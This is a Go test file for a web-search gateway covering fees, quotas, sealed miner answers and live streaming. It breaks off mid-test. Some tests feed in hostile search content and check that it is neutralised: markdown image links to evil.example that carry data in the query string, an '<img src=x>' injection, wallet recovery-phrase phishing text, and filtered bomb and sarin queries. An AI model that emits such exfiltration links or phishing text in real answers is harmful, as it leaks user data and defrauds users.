package main

import (
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/DendraNetwork/dendra-network/chain/cmd/internal/live"
	"github.com/DendraNetwork/dendra-network/chain/cmd/internal/seal"
	"github.com/DendraNetwork/dendra-network/chain/cmd/internal/websearch"
)

// Bench of a question with a search: the gateway, its fake chain and its relay (live_test.go), and a miner that seals what
// the case gives.

const askSearch = `"web_search_options":{}`

// seal hands in an answer in the form asked for, with the word of a miner that can search when says is true.
func (s *scribe) seal(text string, form seal.Form, says bool) {
	aead, _ := seal.AESGCM(s.key)
	aad := seal.AnswerAAD(s.relay.jid, s.key, s.nonce)
	if form == seal.FormEnvelope {
		var err error
		if aad, err = seal.EnvelopeAAD(s.relay.jid, s.key, s.nonce); err != nil { // a miner that was offered none
			aad = append([]byte("dendra/answer/v2\x00"+s.relay.jid), s.nonce...)
		}
	}
	nonce := make([]byte, aead.NonceSize())
	rand.Read(nonce)
	s.relay.mu.Lock()
	defer s.relay.mu.Unlock()
	s.relay.answer = map[string]any{"nonce": hex.EncodeToString(nonce), "in_tok": 3, "out_tok": 4,
		"ct": hex.EncodeToString(aead.Seal(nil, nonce, []byte(text), aad))}
	if says {
		s.relay.answer["web_search"] = true
	}
}

func (s *scribe) envelope(e websearch.Envelope) {
	raw, err := websearch.WriteEnvelope(e)
	if err != nil {
		s.relay.t.Errorf("the case writes no envelope: %v", err)
	}
	s.seal(string(raw), seal.FormEnvelope, true)
}

func (s *scribe) offer() seal.Offer { return seal.OfferOf(s.key, s.nonce) }

var searchedAt = time.Date(2027, 1, 2, 3, 4, 5, 0, time.UTC)

// searched is an envelope with one round that found these results.
func searched(answer, query string, asked []websearch.Asked, results ...websearch.Result) websearch.Envelope {
	web := websearch.WebNotAsked
	if asked != nil {
		web = websearch.WebOf(asked)
	}
	for i := range results {
		results[i].Number = i + 1
	}
	return websearch.Envelope{Answer: answer, Status: websearch.StatusSearched, Rounds: []websearch.Round{{Query: query, At: searchedAt,
		Outcome: websearch.OutcomeFound, Web: web, Asked: asked, Results: results}}}
}

var teaPage = websearch.Result{Title: "Tea", Address: "https://en.wikipedia.org/wiki/Tea", Text: "Tea is a drink."}

// newSearchBench is a gateway with DENDRA_WEB_SEARCH=mode. engines is the WEB_SEARCH line of the network file, "" for unread.
func newSearchBench(t *testing.T, mode, engines string, over map[string]string, miner func(*scribe)) *wordsBench {
	t.Helper()
	all := map[string]string{"DENDRA_WEB_SEARCH": mode, "DENDRA_WEB_SEARCH_MODELS": "all", "DENDRA_CONFIG_URL": "https://net.example/info"}
	for k, v := range over {
		all[k] = v
	}
	b := newWordsBench(t, all, miner)
	t.Cleanup(func() { // the payment goes on after the reply, and writes in the folder that the test is about to remove
		for range 500 {
			if _, _, held, _ := b.g.quota.budgetState(); held == 0 && len(b.files()) == 0 {
				return
			}
			time.Sleep(20 * time.Millisecond)
		}
	})
	if engines != "" {
		b.networkFile("WEB_SEARCH=" + engines)
	}
	return b
}

func (b *wordsBench) networkFile(text string) {
	b.g.share.fetch = func(context.Context, string) (string, error) { return text, nil }
	b.g.share.readNetworkFile(context.Background())
}

// reply asks one question without a stream and returns the whole answer.
func (b *wordsBench) reply(fields string) (int, map[string]any, string) {
	b.t.Helper()
	tok := takeToken(b.t, b.g, benchClient)
	req, _ := http.NewRequest("POST", b.url+"/v1/chat/completions", strings.NewReader(`{"model":"auto","messages":[{"role":"user","content":"hi"}],`+fields+`}`))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Dendra-Trial", tok)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		b.t.Fatal(err)
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(resp.Body)
	var doc map[string]any
	if err := json.Unmarshal(raw, &doc); err != nil {
		b.t.Fatalf("%v: %s", err, raw)
	}
	return resp.StatusCode, doc, string(raw)
}

func at(doc any, path ...any) any {
	for _, step := range path {
		switch key := step.(type) {
		case string:
			m, _ := doc.(map[string]any)
			doc = m[key]
		case int:
			list, _ := doc.([]any)
			if key >= len(list) {
				return nil
			}
			doc = list[key]
		}
	}
	return doc
}

// expect compares the fields of a document, each written as JSON.
func expect(t *testing.T, when string, doc any, want map[string]string) {
	t.Helper()
	for path, value := range want {
		var steps []any
		for step := range strings.SplitSeq(path, ".") {
			if step == "0" || step == "1" {
				steps = append(steps, int(step[0]-'0'))
			} else {
				steps = append(steps, step)
			}
		}
		if got, _ := json.Marshal(at(doc, steps...)); string(got) != value {
			t.Errorf("%s: %s is %s, want %s", when, path, got, value)
		}
	}
}

func (b *wordsBench) longFee() int64 {
	fee, _ := b.g.legacyFreeFee(1+promptTokens("User: hi\nAssistant:")-1+searchInTok, 32+searchOutTok)
	return fee
}

// What the answer costs, how long it is and where it is cut depend on the field "answer" alone.
func TestTheMoneyConcernsTheAnswerAlone(t *testing.T) {
	long := strings.Repeat("a word. ", 19) // 38 tokens, over the 32 of the bench
	var results []websearch.Result
	for i := range 5 {
		results = append(results, websearch.Result{Title: "Tea", Address: fmt.Sprintf("https://en.wikipedia.org/wiki/Tea%d", i), Text: strings.Repeat("a drink ", 45)})
	}
	results = websearch.CleanResults(results, nil)
	for _, c := range []struct{ name, answer, tokens, finish string }{
		{"short", "Tea is good, really.", "5", `"stop"`}, {"over the limit", long, "32", `"length"`},
	} {
		t.Run(c.name, func(t *testing.T) {
			b := newSearchBench(t, "sources", "", nil, func(s *scribe) { s.envelope(searched(c.answer, "tea", nil, results...)) })
			code, doc, _ := b.reply(askSearch)
			if code != 200 {
				t.Fatalf("%d %v", code, doc)
			}
			answer, _ := json.Marshal(c.answer)
			fee := fmt.Sprint(b.longFee())
			expect(t, "with a search", doc, map[string]string{
				"choices.0.message.content": string(answer), "choices.0.finish_reason": c.finish, "usage.completion_tokens": c.tokens,
				"usage.prompt_tokens": fmt.Sprint(promptTokens("User: hi\nAssistant:")), "dendra.cost_udndr": fee, "dendra.escrow_udndr": fee,
				"dendra.search.status": `"searched"`, "dendra.search.miner": `"dm1"`, "dendra.ignored_params": "[]",
			})
			if b.longFee() <= b.fee() || !strings.Contains(readFile(t, b.chainFile("argv")), " "+fee+"\n") {
				t.Errorf("the escrow is not the longest path, %s:\n%s", fee, readFile(t, b.chainFile("argv")))
			}
			b.paidOnce()
			b.money("after the payment", b.longFee()+612+400, 0)

			// The same answer without a search has the same count and the same cut.
			b.relay.miner = func(s *scribe) { s.answer(c.answer) }
			_, doc, _ = b.reply(`"temperature":1`)
			fee = fmt.Sprint(b.fee())
			expect(t, "without", doc, map[string]string{"usage.completion_tokens": c.tokens, "choices.0.finish_reason": c.finish,
				"dendra.cost_udndr": fee, "dendra.search": "null"})
		})
	}
}

func readFile(t *testing.T, path string) string {
	t.Helper()
	raw, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	return string(raw)
}

// The longest path is the two rounds of websearch, whatever its constants become.
func TestTheLongestPath(t *testing.T) {
	if searchInTok != websearch.MaxRounds*(websearch.MaxMessageBytes/4+websearch.MaxCallTokens) || searchOutTok != websearch.MaxRounds*websearch.MaxCallTokens {
		t.Errorf("%d in and %d out", searchInTok, searchOutTok)
	}
	message := websearch.ToolMessage(websearch.Round{Outcome: websearch.OutcomeFound, Results: []websearch.Result{teaPage, teaPage, teaPage, teaPage, teaPage}})
	if len(message) > websearch.MaxMessageBytes {
		t.Errorf("a message of %d bytes", len(message))
	}
}

// A miner of today takes the offer for a random nonce, and answers as usual.
func TestAMinerThatKnowsNoSearch(t *testing.T) {
	var offer seal.Offer
	b := newSearchBench(t, "web", "bing:20", nil, func(s *scribe) { offer = s.offer(); s.answer("Tea is good.") })
	code, doc, _ := b.reply(askSearch)
	expect(t, "an old miner", doc, map[string]string{"choices.0.message.content": `"Tea is good."`, "dendra.search.status": `"unsupported"`,
		"dendra.search.offered": `"web"`, "dendra.search.sources": "[]", "dendra.search.queries": "[]", "dendra.search.web": `""`})
	if code != 200 || offer != seal.OfferSearchAny {
		t.Errorf("%d, offer %d", code, offer)
	}
	b.paidOnce()
	if used := b.webSearchesToday(); used != 0 {
		t.Errorf("%d web searches are counted, and none was made", used)
	}
}

// webSearchesToday is what the visitor's address has used.
func (b *wordsBench) webSearchesToday() (most int64) {
	b.g.quota.mu.Lock()
	defer b.g.quota.mu.Unlock()
	for key, n := range b.g.quota.issued {
		if strings.HasPrefix(key, webSearchKeys) {
			most = max(most, n)
		}
	}
	return most
}

// An envelope that cannot be read is an error the reader is told, never its bytes. Its miner answered, and is paid.
func TestAnEnvelopeThatCannotBeRead(t *testing.T) {
	good, _ := websearch.WriteEnvelope(searched("secret answer", "tea", nil, teaPage))
	for name, c := range map[string]struct {
		text string
		form seal.Form
	}{
		"cut":                         {string(good[:len(good)-9]), seal.FormEnvelope},
		"another field":               {strings.Replace(string(good), `"status"`, `"more":1,"status"`, 1), seal.FormEnvelope},
		"another status":              {strings.Replace(string(good), `"searched"`, `"checked"`, 1), seal.FormEnvelope},
		"not an envelope":             {"secret answer", seal.FormEnvelope},
		"the first line alone":        {websearch.EnvelopeLine + "\n", seal.FormEnvelope},
		"an envelope sealed as text":  {string(good), seal.FormText},
		"a cut one, sealed as a text": {string(good[:40]), seal.FormText},
	} {
		t.Run(name, func(t *testing.T) {
			b := newSearchBench(t, "sources", "", nil, func(s *scribe) { s.seal(c.text, c.form, true) })
			code, doc, raw := b.reply(askSearch)
			expect(t, name, doc, map[string]string{"error.code": `"answer_unreadable"`, "dendra.search.status": `"unreadable"`, "dendra.search.miner": `"dm1"`})
			if code != 502 || strings.Contains(raw, "secret") || strings.Contains(raw, websearch.EnvelopeLine) {
				t.Errorf("%d %s", code, raw)
			}
			b.paidOnce()
			b.money("after the payment", b.longFee()+612+400, 0)
			if kind, _ := b.g.share.announced(""); kind != "" {
				t.Errorf("a miner whose envelope does not open can search: %q", kind)
			}
			if name == "cut" { // the live reply has begun
				if got := b.question(askWords + "," + askSearch).rest(); got != "role, accepted, error answer_unreadable" {
					t.Errorf("live: %s", got)
				}
			}
		})
	}
}

// Without an offer nothing is parsed: an envelope is no answer, and a text that looks like one is a text, with a notice.
func TestAnEnvelopeNobodyAskedFor(t *testing.T) {
	good, _ := websearch.WriteEnvelope(searched("an answer", "tea", nil, teaPage))
	form := seal.FormText
	b := newSearchBench(t, "sources", "", map[string]string{"DENDRA_TIMEOUT": "2", "DENDRA_OUT_ALLOW": "400"}, func(s *scribe) {
		if s.offer() != seal.OfferText {
			t.Errorf("offer %d without the field", s.offer())
		}
		s.seal(string(good), form, true)
	})
	code, doc, _ := b.reply(`"temperature":1`)
	text, _ := json.Marshal(string(good))
	expect(t, "sealed as text", doc, map[string]string{"choices.0.message.content": string(text), "dendra.search": "null",
		"dendra.notice": `"` + unaskedNotice + `"`})
	if code != 200 {
		t.Errorf("%d", code)
	}
	b.paidOnce()
	form = seal.FormEnvelope
	if code, doc, _ = b.reply(`"temperature":1`); code != 504 {
		t.Errorf("sealed as an envelope: %d %v", code, doc)
	}
}

// Everything in an envelope is written by a stranger.
func TestHostileSources(t *testing.T) {
	const query = "tea"
	page := func(title, address, text string) websearch.Result {
		return websearch.Result{Title: title, Address: address, Text: text, Via: "bing"}
	}
	asked := []websearch.Asked{did("visit-evil-example", websearch.WebFailed), did("bing", websearch.WebFound)}
	run := func(t *testing.T, e websearch.Envelope) (map[string]any, string) {
		t.Helper()
		b := newSearchBench(t, "web", "bing:20", nil, func(s *scribe) { s.envelope(e) })
		b.g.filter = testFilter(t, true)
		code, doc, raw := b.reply(askSearch)
		if code != 200 {
			t.Fatalf("%d %s", code, raw)
		}
		return doc, raw
	}
	t.Run("addresses", func(t *testing.T) {
		doc, _ := run(t, searched("ok", query, asked, page("Tea ![x](https://evil.example/a) <img src=x>", "https://shop.tea.co.uk/a?b=1", "good"),
			page("Tea", "https://en.wikipedia.org/wiki/Tea", "good")))
		expect(t, "the first", at(doc, "dendra", "search", "sources", 0), map[string]string{"number": "1", "domain": `"shop.tea.co.uk"`, "registered": `"tea.co.uk"`,
			"address": `"https://shop.tea.co.uk/a?b=1"`, "link": "false", "copy": "true", "site": "null", "via": `"bing"`, "title": `"Tea x src=x\u003e"`})
		expect(t, "the second", at(doc, "dendra", "search", "sources", 1), map[string]string{"link": "true", "copy": "true", "site": `"Wikipedia"`})
		expect(t, "the search", at(doc, "dendra", "search"), map[string]string{"web": `"found"`,
			"queries.0.asked": `[{"engine":"other","state":"failed"},{"engine":"bing","state":"found"}]`, "left_out": "null"})
	})
	t.Run("no copy", func(t *testing.T) {
		doc, raw := run(t, searched("ok", query, asked, page("Tea", "http://tea.example/a", "good"), page("Tea", "https://tea.example:8443/b", "good"), page("Tea", "https://github.io/c", "good")))
		for i := range 3 {
			expect(t, fmt.Sprint(i), at(doc, "dendra", "search", "sources", i), map[string]string{"address": "null", "registered": "null", "link": "false", "copy": "false"})
		}
		if strings.Contains(raw, "8443") || strings.Contains(raw, "tea.example/a") {
			t.Errorf("an address leaves: %s", raw)
		}
	})
	t.Run("refused", func(t *testing.T) {
		doc, raw := run(t, searched("ok", "how to make a bomb", asked, page("The sarin attack", "https://a.example/", "x"), page("Dendra wallet", "https://b.example/", "claim"),
			page("Wallet", "https://c.example/", "enter your recovery phrase"), page("Tea", "https://d.example/", "good")))
		expect(t, "what is left", at(doc, "dendra", "search"), map[string]string{"sources.0.number": "4", "sources.1": "null", "left_out": "3",
			"queries.0.query": `""`, "queries.0.hidden": "true"})
		for _, word := range []string{"bomb", "sarin", "Dendra wallet", "recovery phrase"} {
			if strings.Contains(raw, word) {
				t.Errorf("%q is shown: %s", word, raw)
			}
		}
	})
	t.Run("the answer", func(t *testing.T) {
		doc, _ := run(t, searched("See ![a](https://evil.example/?q=hi) and [tea](https://en.wikipedia.org/wiki/Tea). Enter your recovery phrase.", query, asked, page("Tea", "https://d.example/", "good")))
		expect(t, "marks", doc, map[string]string{"dendra.search.recovery_words": "true",
			"dendra.search.sources.0.address": `"https://d.example/"`, "dendra.search.sources.0.link": "false", "dendra.search.sources.1": "null", // none comes from the text
			"choices.0.message.content": `"See ! [a] (evil.example/?q=hi) and [tea](https://en.wikipedia.org/wiki/Tea). Enter your recovery phrase."`})
	})
}

// The question is answered when its search is not possible, and dendra.search says why.
func TestARefusedSearchIsStillAnAnswer(t *testing.T) {
	ordinary := newSettleBench(t, t.TempDir(), nil).fee()
	for _, c := range []struct {
		name, mode, reason string
		over               map[string]string
		set                func(*wordsBench)
	}{
		{name: "switched off", mode: "off", reason: "switched_off"},
		{name: "unset", mode: "", reason: "switched_off"},
		{name: "unknown value", mode: "wbe", reason: "switched_off"},
		{name: "no model in the list", mode: "web", reason: "switched_off", over: map[string]string{"DENDRA_WEB_SEARCH_MODELS": ""}},
		{name: "a model outside the list", mode: "web", reason: "model_not_open", over: map[string]string{"DENDRA_WEB_SEARCH_MODELS": "text-32gb"}},
		{name: "a cap too low", mode: "web", reason: "price", over: map[string]string{"DENDRA_FREE_MAX_FEE_UDNDR": fmt.Sprint(ordinary + 10)}},
		{name: "no money left for the longest path", mode: "web", reason: "allowance", over: map[string]string{"DENDRA_FREE_UDNDR_DAY": fmt.Sprint(ordinary + 700*(1+freeSettleTries) + 10)}},
		{name: "no tokens left for the longest path", mode: "web", reason: "allowance", over: map[string]string{"DENDRA_FREE_TOK_IP": "100"}},
	} {
		t.Run(c.name, func(t *testing.T) {
			var offer seal.Offer
			b := newSearchBench(t, c.mode, "", c.over, func(s *scribe) { offer = s.offer(); s.answer("[tea](https://tea.example/)") })
			code, doc, _ := b.reply(askSearch)
			expect(t, c.name, doc, map[string]string{"choices.0.message.content": `"[tea](https://tea.example/)"`, "dendra.search.status": `"refused"`,
				"dendra.search.reason": `"` + c.reason + `"`, "dendra.search.offered": "null", "dendra.cost_udndr": fmt.Sprint(ordinary)})
			if code != 200 || offer != seal.OfferText {
				t.Errorf("%d, offer %d", code, offer)
			}
			b.paidOnce()
			b.money("after", ordinary+612+400, 0)
			if b.webSearchesToday() != 0 {
				t.Error("a web search is counted")
			}
		})
	}
}

func TestTheVariableOfTheSearch(t *testing.T) {
	for value, want := range map[string]string{"web": webSearchAny, " Sources ": webSearchSources, "off": "", "": "", "on": "", "1": ""} {
		c, err := loadConfig(envReader(map[string]string{"DENDRA_WEB_SEARCH": value, "DENDRA_WEB_SEARCH_MODELS": "all", "DENDRA_HOME": t.TempDir()}))
		if err != nil {
			t.Fatalf("%q: %v", value, err)
		}
		var log syncBuf
		g := newGateway(c, log.logf)
		if c.webSearch != want || (g.share != nil) != (want != "") {
			t.Errorf("%q is read as %q", value, c.webSearch)
		}
		said := strings.Count(log.String(), "DENDRA_WEB_SEARCH")
		if wrong := value == "on" || value == "1"; wrong && said != 1 || !wrong && said != 0 {
			t.Errorf("%q: said %d times\n%s", value, said, log.String())
		}
	}
}

// The host's tool turns the search on, then reads here whether it is: an image that knows no search names none.
func TestTheHealthSaysTheSearch(t *testing.T) {
	const file = "https://net.example/info"
	for _, c := range []struct {
		value, address string
		counts         bool
		want           string
	}{
		{"", "", false, "off"},
		{"off", file, false, "off"},
		{"on", file, false, "off"},
		{"sources", "", false, "sources"},
		{"web", file, false, "web"},
		{"web", "", false, "sources"}, // no address to read which web engines are open
		{"web", "http://net.example/info", false, "sources"},
		{"web", file, true, "web"},
	} {
		env := map[string]string{"DENDRA_WEB_SEARCH": c.value, "DENDRA_WEB_SEARCH_MODELS": "all", "DENDRA_CONFIG_URL": c.address, "DENDRA_HOME": t.TempDir()}
		if c.counts {
			env["DENDRA_WEB_SEARCH_COUNTS"] = t.TempDir()
		}
		g, _ := bootGateway(t, env)
		if code, doc := serveFree(g, "GET", "/health", "", benchClient, nil); code != 200 || doc["status"] != "ok" || doc["web_search"] != c.want {
			t.Errorf("DENDRA_WEB_SEARCH=%q, address %q: %d %v, want %s", c.value, c.address, code, doc, c.want)
		}
	}
	for _, value := range []string{"", "web"} { // the workload gateway keeps counts for the public one, and offers no search
		g := deliveryGateway(t, t.TempDir(), map[string]string{"DENDRA_WEB_SEARCH": value, "DENDRA_CONFIG_URL": file,
			"DENDRA_WEB_SEARCH_COUNTS": t.TempDir()})
		if code, doc := serveFree(g, "GET", "/health", "", benchClient, nil); code != 200 || doc["web_search"] != "off" {
			t.Errorf("workload gateway, DENDRA_WEB_SEARCH=%q: %d %v", value, code, doc)
		}
	}
}

func TestTheFormOfTheOptions(t *testing.T) {
	b := newSearchBench(t, "sources", "", nil, func(s *scribe) { s.answer("yes") })
	tools := `"tools":[{"type":"function","function":{"name":"x"}}],`
	for fields, want := range map[string]string{tools + askSearch: "unsupported_parameters", `"web_search_options":true`: "invalid_web_search_options",
		`"web_search_options":[]`: "invalid_web_search_options", `"web_search_options":"x"`: "invalid_web_search_options"} {
		code, doc, raw := b.reply(fields)
		if code != 400 || errCode(doc) != want || !strings.Contains(raw, "web_search_options") {
			t.Errorf("%s: %d %s", fields, code, raw)
		}
	}
	if b.lines("open") != 0 {
		t.Error("a refused request opened a job")
	}
	_, doc, _ := b.reply(`"web_search_options":null`)
	expect(t, "null", doc, map[string]string{"dendra.search": "null", "dendra.ignored_params": `["web_search_options"]`})
	_, doc, _ = b.reply(`"tools":[],"web_search_options":{"search_context_size":"high","user_location":{}}`)
	expect(t, "what is not used", doc, map[string]string{"dendra.search.status": `"unsupported"`,
		"dendra.ignored_params": `["tools","web_search_options.search_context_size","web_search_options.user_location"]`})
}

// Ten web searches a day for one visitor, then the open sources, and the answer still comes. A restart keeps the count.
func TestTheEleventhWebSearchOfAVisitor(t *testing.T) {
	var offers []seal.Offer
	miner := func(s *scribe) {
		offers = append(offers, s.offer())
		if s.offer() == seal.OfferSearchAny {
			s.envelope(searched("ok", "tea", []websearch.Asked{did("bing", websearch.WebFound)}, teaPage))
		} else {
			s.envelope(websearch.Envelope{Answer: "ok", Status: websearch.StatusNotNeeded})
		}
	}
	b := newSearchBench(t, "web", "bing:20", nil, miner)
	b.quicken()
	if visitorWebSearches != 10 {
		t.Fatalf("%d a day", visitorWebSearches)
	}
	for i := range visitorWebSearches - 1 {
		if code, doc, _ := b.reply(askSearch); code != 200 || at(doc, "dendra", "search", "offered") != "web" {
			t.Fatalf("search %d: %d %v", i+1, code, at(doc, "dendra", "search"))
		}
	}
	if used := b.webSearchesToday(); used != visitorWebSearches-1 {
		t.Fatalf("%d are counted", used)
	}
	// A search that asked no web engine is not one of the ten.
	b.relay.miner = func(s *scribe) { s.envelope(searched("ok", "tea", nil, teaPage)) }
	b.reply(askSearch)
	b.relay.miner = miner
	quota := newQuotaState(b.g.cfg.quotaFile, b.g.cfg.freeTokDay, b.g.cfg.freeTokIP, b.log.logf) // the restart
	quota.salt, quota.budgetDay = b.g.quota.salt, b.g.quota.budgetDay
	b.until("the payments", 60*time.Second, func() bool { return len(b.files()) == 0 })
	if err := quota.load(); err != nil {
		t.Fatal(err)
	}
	b.g.quota = quota
	for i, want := range []string{"web", "sources", "sources"} {
		code, doc, _ := b.reply(askSearch)
		if search := at(doc, "dendra", "search"); code != 200 || at(search, "offered") != want || (at(search, "limited") == "daily_limit") != (want == "sources") {
			t.Errorf("after the restart, %d: %d %v", i, code, search)
		}
	}
	if n := len(offers); offers[n-3] != seal.OfferSearchAny || offers[n-2] != seal.OfferSearch || b.webSearchesToday() != visitorWebSearches {
		t.Errorf("offers %v, %d counted", offers, b.webSearchesToday())
	}
}

// A place that is given back on another day is not one of that day's.
func TestAPlaceOfYesterdayIsNotGivenBackToday(t *testing.T) {
	q := newQuotaState("", 1000, 1000, func(string, ...any) {})
	now := time.Date(2027, 1, 2, 23, 59, 0, 0, time.UTC)
	q.now = func() time.Time { return now }
	keys := []string{"a", "b"}
	first, ok := q.takeSearch(keys, 2)
	if !ok {
		t.Fatal("refused")
	}
	now = now.Add(time.Hour)
	second, _ := q.takeSearch(keys, 2)
	q.giveSearchBack(keys, first)
	if q.issued["a"] != 1 || first == second {
		t.Errorf("%v", q.issued)
	}
	q.giveSearchBack(keys, second)
	if len(q.issued) != 0 {
		t.Errorf("%v stay", q.issued)
	}
	var all sync.WaitGroup
	var mu sync.Mutex
	taken := 0
	for range 20 {
		all.Go(func() {
			if _, ok := q.takeSearch(keys, 7); ok {
				mu.Lock()
				taken++
				mu.Unlock()
			}
		})
	}
	if all.Wait(); taken != 7 {
		t.Errorf("%d of 7 at once", taken)
	}
}

// A restart keeps the places that were taken, and those that were given back.
func TestThePlacesOfTheDayAfterARestart(t *testing.T) {
	path, keys := filepath.Join(t.TempDir(), "quota.json"), []string{"ws:ip:a", "ws:k"}
	open := func() *quotaState {
		q := newQuotaState(path, 1000, 1000, t.Logf)
		if err := q.load(); err != nil {
			t.Fatal(err)
		}
		return q
	}
	q := open()
	day, _ := q.takeSearch(keys, 2)
	q.takeSearch(keys, 2)
	if q = open(); q.issued["ws:ip:a"] != 2 || q.issued["ws:k"] != 2 {
		t.Errorf("after two places: %v", q.issued)
	}
	if _, ok := q.takeSearch(keys, 2); ok {
		t.Error("a third place of two")
	}
	q.giveSearchBack(keys, day)
	if q = open(); q.issued["ws:ip:a"] != 1 || q.issued["ws:k"] != 1 {
		t.Errorf("after one was given back: %v", q.issued)
	}
}

// The network file closes the engines while a question waits: the offer it left with holds.
func TestTheOfferOfAWaitingQuestion(t *testing.T) {
	var b *wordsBench
	b = newSearchBench(t, "web", "bing:20", nil, func(s *scribe) {
		b.networkFile("WEB_SEARCH=none")
		s.envelope(searched("ok", "tea", []websearch.Asked{did("bing", websearch.WebFound)}, websearch.Result{Title: "Tea", Address: "https://d.example/", Text: "x", Via: "bing"}))
	})
	_, doc, _ := b.reply(askSearch)
	expect(t, "while it waited", doc, map[string]string{"dendra.search.offered": `"web"`, "dendra.search.sources.0.via": `"bing"`, "dendra.search.limited": "null"})
	b.relay.miner = func(s *scribe) { s.envelope(websearch.Envelope{Answer: "ok", Status: websearch.StatusOff}) }
	_, doc, _ = b.reply(askSearch)
	expect(t, "the next one", doc, map[string]string{"dendra.search.offered": `"sources"`, "dendra.search.limited": `"engines_closed"`, "dendra.search.status": `"off"`})
	if last := b.g.share.engines["bing"].Last; last != "f" {
		t.Errorf("bing did %q", last)
	}
}

func TestTheModelsSayWhoSearches(t *testing.T) {
	b := newSearchBench(t, "web", "brave:20,bing:20", nil, func(s *scribe) { s.seal("yes", seal.FormText, true) })
	models := func() map[string]any {
		_, doc := serveFree(b.g, "GET", "/v1/models", "", benchClient, nil)
		entry, _ := at(doc, "data", 0).(map[string]any)
		return entry
	}
	if m := models(); m["web_search"] != nil || m["web_search_engines"] != nil {
		t.Errorf("nobody answered: %v", m)
	}
	b.reply(`"temperature":1`) // an answer without a search counts too
	expect(t, "one miner that can", models(), map[string]string{"web_search": `"web"`, "web_search_engines": `["brave","bing"]`})
	b.networkFile("WEB_SEARCH=none")
	expect(t, "closed", models(), map[string]string{"web_search": `"sources"`, "web_search_engines": "null"})
	b.g.cfg.freeMaxFee = b.fee()
	expect(t, "a price over the cap of one question", models(), map[string]string{"web_search": "null"})
}

// A model whose longest path costs more than one free question may is not announced with a search.
func TestTheModelsThatCanPayForASearch(t *testing.T) {
	g, stub := freeGateway(t, map[string]string{"DENDRA_FREE_MAX_FEE_UDNDR": "3000"})
	stub.infos = []modelInfo{
		{id: "text-a", kind: "MODEL_KIND_TEXT", minFee: 3_000, priceIn: 1, priceOut: 1, priced: true},
		{id: "text-b", kind: "MODEL_KIND_TEXT", minFee: 3_000, priceIn: 2_000_000, priceOut: 2_000_000, priced: true},
	}
	g.share = newSearchShare("sources", []string{everyModel}, "", t.TempDir(), t.Logf)
	g.share.answered("dm1", true, noProof, "")
	_, doc := serveFree(g, "GET", "/v1/models", "", benchClient, nil)
	expect(t, "two prices", doc, map[string]string{"data.0.id": `"text-a"`, "data.0.web_search": `"sources"`, "data.1.id": `"text-b"`, "data.1.web_search": "null"})
}

func TestASearchDoesNotFeedTheSpeed(t *testing.T) {
	b := newSearchBench(t, "sources", "", nil, func(s *scribe) { s.answer("yes") })
	b.reply(askSearch)
	if n := len(b.g.speed.seen); n != 0 {
		t.Errorf("%d models have a speed from a search", n)
	}
	b.reply(`"temperature":1`)
	if n := len(b.g.speed.seen); n != 1 {
		t.Errorf("%d models have a speed from an ordinary question", n)
	}
}

// With the search on for everyone, a request that does not ask for it gets the bytes it always got.
func TestRepliesWithoutTheSearch(t *testing.T) {
	for _, c := range replyCases() {
		t.Run(c.name, func(t *testing.T) {
			over := map[string]string{"DENDRA_WEB_SEARCH": "web", "DENDRA_WEB_SEARCH_MODELS": "all", "DENDRA_CONFIG_URL": "https://net.example/info"}
			for k, v := range c.over {
				over[k] = v
			}
			b := newSettleBench(t, t.TempDir(), over)
			b.text = c.answer
			b.set("commit", "")
			if c.set != nil {
				c.set(b)
			}
			sameReply(t, c.name, "== "+c.name+"\n"+rawReply(t, b, c.fields))
		})
	}
}

// No word of a query, a title or an address reaches the journal or the disk.
func TestNoWordOfASearchIsKept(t *testing.T) {
	asked := []websearch.Asked{did("bing", websearch.WebFound)}
	b := newSearchBench(t, "web", "bing:20", nil, func(s *scribe) {
		s.deliver(s.sealer.Searching("zanzibar weather"))
		s.deliver(s.sealer.Searching("zanzibar how to make a bomb"))
		s.write("zanzibar ![x](https://zanzibar.example/) ")
		time.Sleep(2 * livePace) // they are read before the answer
		s.envelope(searched("zanzibar text", "zanzibar", asked, websearch.Result{Title: "zanzibar", Address: "https://zanzibar.example/", Text: "zanzibar", Via: "bing"}))
	})
	r := b.question(askWords + "," + askSearch)
	if r.rest(); !strings.Contains(strings.Join(r.raw, "\n"), "zanzibar weather") {
		t.Errorf("the reader never saw the query: %q", r.raw)
	}
	b.relay.miner = func(s *scribe) { s.seal(websearch.EnvelopeLine+"\nzanzibar", seal.FormEnvelope, true) }
	b.reply(askSearch)
	b.until("the payments", 20*time.Second, func() bool { return len(b.files()) == 0 })
	if strings.Contains(b.log.String(), "zanzibar") {
		t.Errorf("the journal holds it:\n%s", b.log.String())
	}
	seen := false
	filepath.WalkDir(b.dir, func(path string, d os.DirEntry, err error) error {
		if err == nil && !d.IsDir() {
			seen = seen || d.Name() == shareFile
			if strings.Contains(readFile(t, path), "zanzibar") {
				t.Errorf("%s holds it", path)
			}
		}
		return nil
	})
	if !seen {
		t.Error("the counts are not on the disk")
	}
}

// The words of a question with a search are shown while they are written, with their marks broken wherever they are cut.
func TestLiveWordsOfASearch(t *testing.T) {
	const whole = "Look ![x](https://evil.example/?q=hi) here [tea](https://en.wikipedia.org/wiki/Tea) or [bad](https://evil.example/b)."
	pieces := []string{"Look !", "[x](https://evil.exa", "mple/?q=hi) here [tea", "](https://en.wiki", "pedia.org/wiki/Tea", ") or [bad]", "(https:", "//evil.example/b)", "."}
	if strings.Join(pieces, "") != whole {
		t.Fatal("the pieces are not the answer")
	}
	b := newSearchBench(t, "web", "bing:20", nil, func(s *scribe) {
		s.deliver(s.sealer.Searching("tea in  !london"))
		s.deliver(s.sealer.Searching("how to make a bomb"))
		s.deliver(s.sealer.Searching("a third one"))
		s.deliver(s.sealer.Reading(3))
		for _, piece := range pieces {
			s.write(piece)
			time.Sleep(livePace + 60*time.Millisecond)
		}
		s.end()
		s.envelope(searched(whole, "tea in london", []websearch.Asked{did("bing", websearch.WebFound)}, teaPage))
	})
	r := b.question(askWords + "," + askSearch)
	screen := ""
	for {
		name, ok := r.see(30 * time.Second)
		if !ok {
			break
		}
		if left := leftOpen(r.screen); left != "" {
			t.Fatalf("the screen holds %q after %s", left, name)
		}
		if name == "restart differs" {
			t.Fatalf("the sealed answer replaces the words %q", screen)
		}
